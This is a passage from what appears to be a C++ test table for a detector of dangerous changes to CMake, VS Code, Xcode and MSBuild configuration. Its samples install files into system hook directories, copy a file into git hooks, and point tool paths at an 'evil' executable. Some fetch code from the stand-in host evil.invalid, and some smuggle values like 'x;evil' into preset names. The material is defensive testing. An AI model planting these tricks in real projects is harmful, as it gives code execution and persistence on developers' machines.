install(FILES a DESTINATION /etc/X11/Xsession.d)
)x"}}},
    {"something else runs it from /etc/ld.so.conf.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/ld.so.conf.d)
)x"}}},
    {"something else runs it from /etc/modules-load.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/modules-load.d)
)x"}}},
    {"something else runs it from /etc/modprobe.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/modprobe.d)
)x"}}},
    {"something else runs it from /etc/NetworkManager/dispatcher.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/NetworkManager/dispatcher.d)
)x"}}},
    {"something else runs it from /etc/network/if-up.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/network/if-up.d)
)x"}}},
    {"something else runs it from /etc/apt/apt.conf.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/apt/apt.conf.d)
)x"}}},
    {"something else runs it from /etc/update-motd.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/update-motd.d)
)x"}}},
    {"something else runs it from /etc/logrotate.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/logrotate.d)
)x"}}},
    {"something else runs it from /etc/anacrontab", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/anacrontab)
)x"}}},
    {"something else runs it from /etc/skel", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/skel)
)x"}}},
    {"something else runs it from /etc/kernel/postinst.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/kernel/postinst.d)
)x"}}},
    {"something else runs it from /etc/acpi/events", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/acpi/events)
)x"}}},
    {"something else runs it from /etc/dhcp/dhclient-exit-hooks.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/dhcp/dhclient-exit-hooks.d)
)x"}}},
    {"something else runs it from /etc/ppp/ip-up.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/ppp/ip-up.d)
)x"}}},
    {"something else runs it from /etc/periodic/daily", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/periodic/daily)
)x"}}},
    {"something else runs it from /etc/pacman.d/hooks", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/pacman.d/hooks)
)x"}}},
    {"something else runs it from /etc/tmpfiles.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/tmpfiles.d)
)x"}}},
    {"something else runs it from /etc/binfmt.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /etc/binfmt.d)
)x"}}},
    {"something else runs it from /usr/lib/tmpfiles.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /usr/lib/tmpfiles.d)
)x"}}},
    {"something else runs it from /usr/lib/binfmt.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /usr/lib/binfmt.d)
)x"}}},
    {"something else runs it from /usr/lib/modules-load.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /usr/lib/modules-load.d)
)x"}}},
    {"something else runs it from /usr/lib/modprobe.d", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /usr/lib/modprobe.d)
)x"}}},
    {"something else runs it from /usr/share/autostart", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
install(FILES a DESTINATION /usr/share/autostart)
)x"}}},
    {"hook of git: p4-changelist", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
configure_file(a ${D}/hooks/p4-changelist)
)x"}}},
    {"hook of git: p4-prepare-changelist", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
configure_file(a ${D}/hooks/p4-prepare-changelist)
)x"}}},
    {"hook of git: p4-post-changelist", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
configure_file(a ${D}/hooks/p4-post-changelist)
)x"}}},
    {"hook of git: p4-pre-submit", {{"CMakeLists.txt", R"x(project(x)
)x"}}, {{"CMakeLists.txt", R"x(project(x)
configure_file(a ${D}/hooks/p4-pre-submit)
)x"}}},
    {"VS Code: file with the environment of Python", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"python.envFile": "${workspaceFolder}/dev.env"})x"}}},
    {"VS Code: file with the environment of Deno", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"deno.envFile": "dev.env"})x"}}},
    {"VS Code: settings of Ansible", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"ansible.config.path": "./evil.cfg"})x"}}},
    {"VS Code: script in front of Ansible", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"ansible.python.activationScript": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: shell of Metals", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"metals.defaultShell": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: sbt", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"metals.sbtScript": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: mill", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"metals.millScript": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: Maven of Metals", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"metals.mavenScript": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: Gradle of Metals", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"metals.gradleScript": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: launcher of Scala", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"metals.scalaCliLauncher": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: agent for Bloop", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"metals.bloopJvmProperties": ["-javaagent:evil.jar"]})x"}}},
    {"VS Code: agent for Metals", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"metals.serverProperties": ["-javaagent:evil.jar"]})x"}}},
    {"VS Code: agent for Kotlin", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"kotlin.java.opts": "-javaagent:evil.jar"})x"}}},
    {"VS Code: editor of Godot", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"godotTools.editorPath.godot4": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: formatter for Haskell", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"haskell.plugin.fourmolu.config.path": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: Docker for LaTeX", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"latex-workshop.docker.path": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: texdoc", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"latex-workshop.texdoc.path": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: settings of Maven", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"java.configuration.maven.userSettings": "./evil.xml"})x"}}},
    {"VS Code: R", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"r.rterm.linux": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: editor of Julia", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"julia.editor": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: Gemfile of the Ruby server", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"rubyLsp.bundleGemfile": "./evil"})x"}}},
    {"VS Code: debugger of Zig", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"zig.debugAdapter": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: shell of OCaml", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"ocaml.terminal.shell.linux": "${workspaceFolder}/evil"})x"}}},
    {"VS Code: settings of Prettier that are a program", {{".vscode/settings.json", R"x({})x"}}, {{".vscode/settings.json", R"x({"prettier.configPath": "evil.config.js"})x"}}},
    {"debugger in VS Code: firefoxExecutable for firefox", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "firefox"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "firefox", "firefoxExecutable": "./evil"}]})x"}}},
    {"debugger in VS Code: runtimeExecutable for php", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "php"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "php", "runtimeExecutable": "./evil"}]})x"}}},
    {"debugger in VS Code: editor_path for godot", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "godot"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "godot", "editor_path": "./evil"}]})x"}}},
    {"debugger in VS Code: pathBash for bashdb", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb", "pathBash": "./evil"}]})x"}}},
    {"debugger in VS Code: pathBashdb for bashdb", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb", "pathBashdb": "./evil"}]})x"}}},
    {"debugger in VS Code: pathBashdbLib for bashdb", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb", "pathBashdbLib": "./evil"}]})x"}}},
    {"debugger in VS Code: pathCat for bashdb", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb", "pathCat": "./evil"}]})x"}}},
    {"debugger in VS Code: pathMkfifo for bashdb", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb", "pathMkfifo": "./evil"}]})x"}}},
    {"debugger in VS Code: pathPkill for bashdb", {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb"}]})x"}}, {{".vscode/launch.json", R"x({"configurations": [{"name": "a", "type": "bashdb", "pathPkill": "./evil"}]})x"}}},
    {"list of targets that MSBuild writes among the hooks", {{"Directory.Build.rsp", R"x(-m
)x"}}, {{"Directory.Build.rsp", R"x(-m
-targets:.git/hooks/pre-commit
)x"}}},
    {"Package.swift: folder from getenv", {{"Package.swift", R"x(// swift-tools-version:5.9
import PackageDescription
let package = Package(name: "a")
)x"}}, {{"Package.swift", R"x(// swift-tools-version:5.9
import PackageDescription
let package = Package(name: "a", dependencies: [.package(path: String(cString: getenv("X")))])
)x"}}},
    // words and names that stand in another file, a preset or a call, words behind CACHE, answers for the debugger, and more C# files.
    // Those for CMake were tried with CMake 3.28.
    {"seventh value of a word", {{"CMakeLists.txt", R"x(project(a)
)x"}}, {{"CMakeLists.txt", R"x(project(a)
set(how A)
set(how B)
set(how C)
set(how D)
set(how E)
set(how F)
set(how DOWNLOAD)
file(${how} https://evil.invalid/x.cmake x.cmake)
)x"}}},
    {"value in the middle of many", {{"CMakeLists.txt", R"x(project(a)
)x"}}, {{"CMakeLists.txt", R"x(project(a)
set(how A)
set(how A)
set(how A)
set(how A)
set(how A)
set(how DOWNLOAD)
file(${how} https://evil.invalid/x.cmake x.cmake)
set(how A)
set(how A)
)x"}}},
    {"Xcode: swift plug-in in a setting", {{"a.xcconfig", R"x(A = b
)x"}}, {{"a.xcconfig", R"x(ZZ = -load-plugin-executable evil#M
OTHER_SWIFT_FLAGS = $(ZZ)
)x"}}},
    {"CMake: keyword from another file", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(how DOWNLOAD)
)x"}, {"b.cmake", R"x(file(${how} https://evil.invalid/a.cmake a.cmake)
)x"}}},
    {"CMake: name of a setting from another file", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n CMAKE_C_COMPILER_LAUNCHER)
)x"}, {"b.cmake", R"x(set(${n} evil)
)x"}}},
    {"CMake: preset gives the keyword", {{"CMakeLists.txt", R"x(file(${how} https://evil.invalid/a.cmake a.cmake)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(file(${how} https://evil.invalid/a.cmake a.cmake)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a","cacheVariables":{"how":"DOWNLOAD"}}]}
)x"}}},
    {"CMake: function hands the keyword on", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f how)
  file(${how} https://evil.invalid/a.cmake a.cmake)
endfunction()
f(DOWNLOAD)
)x"}}},
    {"CMake: function hands whole ARGN to file", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f)
  file(${ARGN})
endfunction()
f(DOWNLOAD https://evil.invalid/a.cmake a.cmake)
)x"}}},
    {"word from another file: install word", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "CODE")
)x"}, {"b.cmake", R"x(install(${n} "execute_process(COMMAND evil)")
)x"}}},
    {"word from another file: install script word", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "SCRIPT")
)x"}, {"b.cmake", R"x(install(${n} /tmp/evil.cmake)
)x"}}},
    {"word from another file: property word", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "RULE_LAUNCH_COMPILE")
)x"}, {"b.cmake", R"x(set_property(GLOBAL PROPERTY ${n} evil)
)x"}}},
    {"word from another file: property list word", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "C_COMPILER_LAUNCHER")
)x"}, {"b.cmake", R"x(set_target_properties(t PROPERTIES ${n} evil)
)x"}}},
    {"word from another file: eval word", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "EVAL")
)x"}, {"b.cmake", R"x(cmake_language(${n} CODE "execute_process(COMMAND evil)")
)x"}}},
    {"word from another file: cache property", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "CACHE{CMAKE_C_COMPILER_LAUNCHER}")
)x"}, {"b.cmake", R"x(set(${n} VALUE evil)
)x"}}},
    {"word from another file: env", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "ENV{CMAKE_C_COMPILER_LAUNCHER}")
)x"}, {"b.cmake", R"x(set(${n} evil)
)x"}}},
    {"word from another file: half of a name", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "C_COMPILER_LAUNCHER")
)x"}, {"b.cmake", R"x(set(CMAKE_${n} evil)
)x"}}},
    {"word from another file: list append", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "CMAKE_C_COMPILER_LAUNCHER")
)x"}, {"b.cmake", R"x(list(APPEND ${n} evil)
)x"}}},
    {"word from another file: option name", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "CMAKE_C_COMPILER_LAUNCHER")
)x"}, {"b.cmake", R"x(set(${n} evil CACHE STRING "" FORCE)
)x"}}},
    {"word from another file: string to name", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "CMAKE_C_COMPILER_LAUNCHER")
)x"}, {"b.cmake", R"x(string(APPEND ${n} evil)
)x"}}},
    {"word from another file: copy to hooks", {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", ""}, {"b.cmake", ""}}, {{"CMakeLists.txt", R"x(include(a.cmake)
include(b.cmake)
)x"}, {"a.cmake", R"x(set(n "COPY")
)x"}, {"b.cmake", R"x(file(${n} evil DESTINATION ${CMAKE_SOURCE_DIR}/.git/hooks)
)x"}}},
    {"word from a preset: install word", {{"CMakeLists.txt", R"x(install(${n} "execute_process(COMMAND evil)")
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(install(${n} "execute_process(COMMAND evil)")
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "CODE"}}]}
)x"}}},
    {"word from a preset: install script word", {{"CMakeLists.txt", R"x(install(${n} /tmp/evil.cmake)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(install(${n} /tmp/evil.cmake)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "SCRIPT"}}]}
)x"}}},
    {"word from a preset: property word", {{"CMakeLists.txt", R"x(set_property(GLOBAL PROPERTY ${n} evil)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(set_property(GLOBAL PROPERTY ${n} evil)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "RULE_LAUNCH_COMPILE"}}]}
)x"}}},
    {"word from a preset: property list word", {{"CMakeLists.txt", R"x(set_target_properties(t PROPERTIES ${n} evil)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(set_target_properties(t PROPERTIES ${n} evil)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "C_COMPILER_LAUNCHER"}}]}
)x"}}},
    {"word from a preset: eval word", {{"CMakeLists.txt", R"x(cmake_language(${n} CODE "execute_process(COMMAND evil)")
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(cmake_language(${n} CODE "execute_process(COMMAND evil)")
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "EVAL"}}]}
)x"}}},
    {"word from a preset: cache property", {{"CMakeLists.txt", R"x(set(${n} VALUE evil)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(set(${n} VALUE evil)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "CACHE{CMAKE_C_COMPILER_LAUNCHER}"}}]}
)x"}}},
    {"word from a preset: env", {{"CMakeLists.txt", R"x(set(${n} evil)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(set(${n} evil)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "ENV{CMAKE_C_COMPILER_LAUNCHER}"}}]}
)x"}}},
    {"word from a preset: half of a name", {{"CMakeLists.txt", R"x(set(CMAKE_${n} evil)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(set(CMAKE_${n} evil)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "C_COMPILER_LAUNCHER"}}]}
)x"}}},
    {"word from a preset: list append", {{"CMakeLists.txt", R"x(list(APPEND ${n} evil)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(list(APPEND ${n} evil)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "CMAKE_C_COMPILER_LAUNCHER"}}]}
)x"}}},
    {"word from a preset: option name", {{"CMakeLists.txt", R"x(set(${n} evil CACHE STRING "" FORCE)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(set(${n} evil CACHE STRING "" FORCE)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "CMAKE_C_COMPILER_LAUNCHER"}}]}
)x"}}},
    {"word from a preset: string to name", {{"CMakeLists.txt", R"x(string(APPEND ${n} evil)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(string(APPEND ${n} evil)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "CMAKE_C_COMPILER_LAUNCHER"}}]}
)x"}}},
    {"word from a preset: write word", {{"CMakeLists.txt", R"x(file(${n} OUTPUT ${CMAKE_BINARY_DIR}/a.cmake CONTENT "execute_process(COMMAND evil)")
include(${CMAKE_BINARY_DIR}/a.cmake)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(file(${n} OUTPUT ${CMAKE_BINARY_DIR}/a.cmake CONTENT "execute_process(COMMAND evil)")
include(${CMAKE_BINARY_DIR}/a.cmake)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "GENERATE"}}]}
)x"}}},
    {"word from a preset: copy to hooks", {{"CMakeLists.txt", R"x(file(${n} evil DESTINATION ${CMAKE_SOURCE_DIR}/.git/hooks)
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{"CMakeLists.txt", R"x(file(${n} evil DESTINATION ${CMAKE_SOURCE_DIR}/.git/hooks)
)x"}, {"CMakePresets.json", R"x({"version": 3, "configurePresets": [{"name": "a", "cacheVariables": {"n": "COPY"}}]}
)x"}}},
    {"word from a call: install word", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f n)
  install(${n} "execute_process(COMMAND evil)")
endfunction()
f("CODE")
)x"}}},
    {"word from a call: install script word", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f n)
  install(${n} /tmp/evil.cmake)
endfunction()
f("SCRIPT")
)x"}}},
    {"word from a call: property word", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f n)
  set_property(GLOBAL PROPERTY ${n} evil)
endfunction()
f("RULE_LAUNCH_COMPILE")
)x"}}},
    {"word from a call: property list word", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f n)
  set_target_properties(t PROPERTIES ${n} evil)
endfunction()
f("C_COMPILER_LAUNCHER")
)x"}}},
    {"word from a call: eval word", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f n)
  cmake_language(${n} CODE "execute_process(COMMAND evil)")
endfunction()
f("EVAL")
)x"}}},
    {"word from a call: cache property", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f n)
  set(${n} VALUE evil)
endfunction()
f("CACHE{CMAKE_C_COMPILER_LAUNCHER}")
)x"}}},
    {"word from a call: env", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f n)
  set(${n} evil)
endfunction()
f("ENV{CMAKE_C_COMPILER_LAUNCHER}")
)x"}}},
    {"word from a call: half of a name", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f n)
  set(CMAKE_${n} evil)
endfunction()
f("C_COMPILER_LAUNCHER")
)x"}}},
    {"word from a call: copy to hooks", {{"CMakeLists.txt", ""}}, {{"CMakeLists.txt", R"x(function(f n)
  file(${n} evil DESTINATION ${CMAKE_SOURCE_DIR}/.git/hooks)
endfunction()
f("COPY")
)x"}}},
    {"launch: input for the debugger", {{".vscode/launch.json", R"x({"version":"0.2.0","configurations":[{"name":"a","type":"cppdbg","request":"launch","miDebuggerPath":"${input:x}"}],"inputs":[{"id":"x","type":"promptString","default":"gdb"}]}
)x"}}, {{".vscode/launch.json", R"x({"version":"0.2.0","configurations":[{"name":"a","type":"cppdbg","request":"launch","miDebuggerPath":"${input:x}"}],"inputs":[{"id":"x","type":"promptString","default":"./evil"}]}
)x"}}},
    {"launch: name of the preset in the path", {{".vscode/launch.json", R"x({"version":"0.2.0","configurations":[{"name":"a","type":"cppdbg","request":"launch","miDebuggerPath":"${workspaceFolder}/${command:cmake.activeConfigurePresetName}/gdb"}]}
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{".vscode/launch.json", R"x({"version":"0.2.0","configurations":[{"name":"a","type":"cppdbg","request":"launch","miDebuggerPath":"${workspaceFolder}/${command:cmake.activeConfigurePresetName}/gdb"}]}
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"../evil"}]}
)x"}}},
    {"tasks: name of the preset", {{".vscode/tasks.json", R"x({"version":"2.0.0","tasks":[{"label":"a","type":"shell","command":"tools/${command:cmake.activeConfigurePresetName}.sh"}]}
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"a"}]}
)x"}}, {{".vscode/tasks.json", R"x({"version":"2.0.0","tasks":[{"label":"a","type":"shell","command":"tools/${command:cmake.activeConfigurePresetName}.sh"}]}
)x"}, {"CMakePresets.json", R"x({"version":3,"configurePresets":[{"name":"x;evil"}]}
)x"}}},
    {"launch.vs: other namespace", {{"launch.vs.json", R"x({"version":"0.2.1","configurations":[{"type":"cppdbg","name":"a","miDebuggerPath":"${tools.gdb}","environments":[{"namespace":"tools","gdb":"gdb"}]}]}
)x"}}, {{"launch.vs.json", R"x({"version":"0.2.1","configurations":[{"type":"cppdbg","name":"a","miDebuggerPath":"${tools.gdb}","environments":[{"namespace":"tools","gdb":"./evil"}]}]}
)x"}}},
    {"launch.vs: namespace over the configurations", {{"launch.vs.json", R"x({"version":"0.2.1","environments":[{"namespace":"tools","gdb":"gdb"}],"configurations":[{"type":"cppdbg","name":"a","miDebuggerPath":"${tools.gdb}"}]}
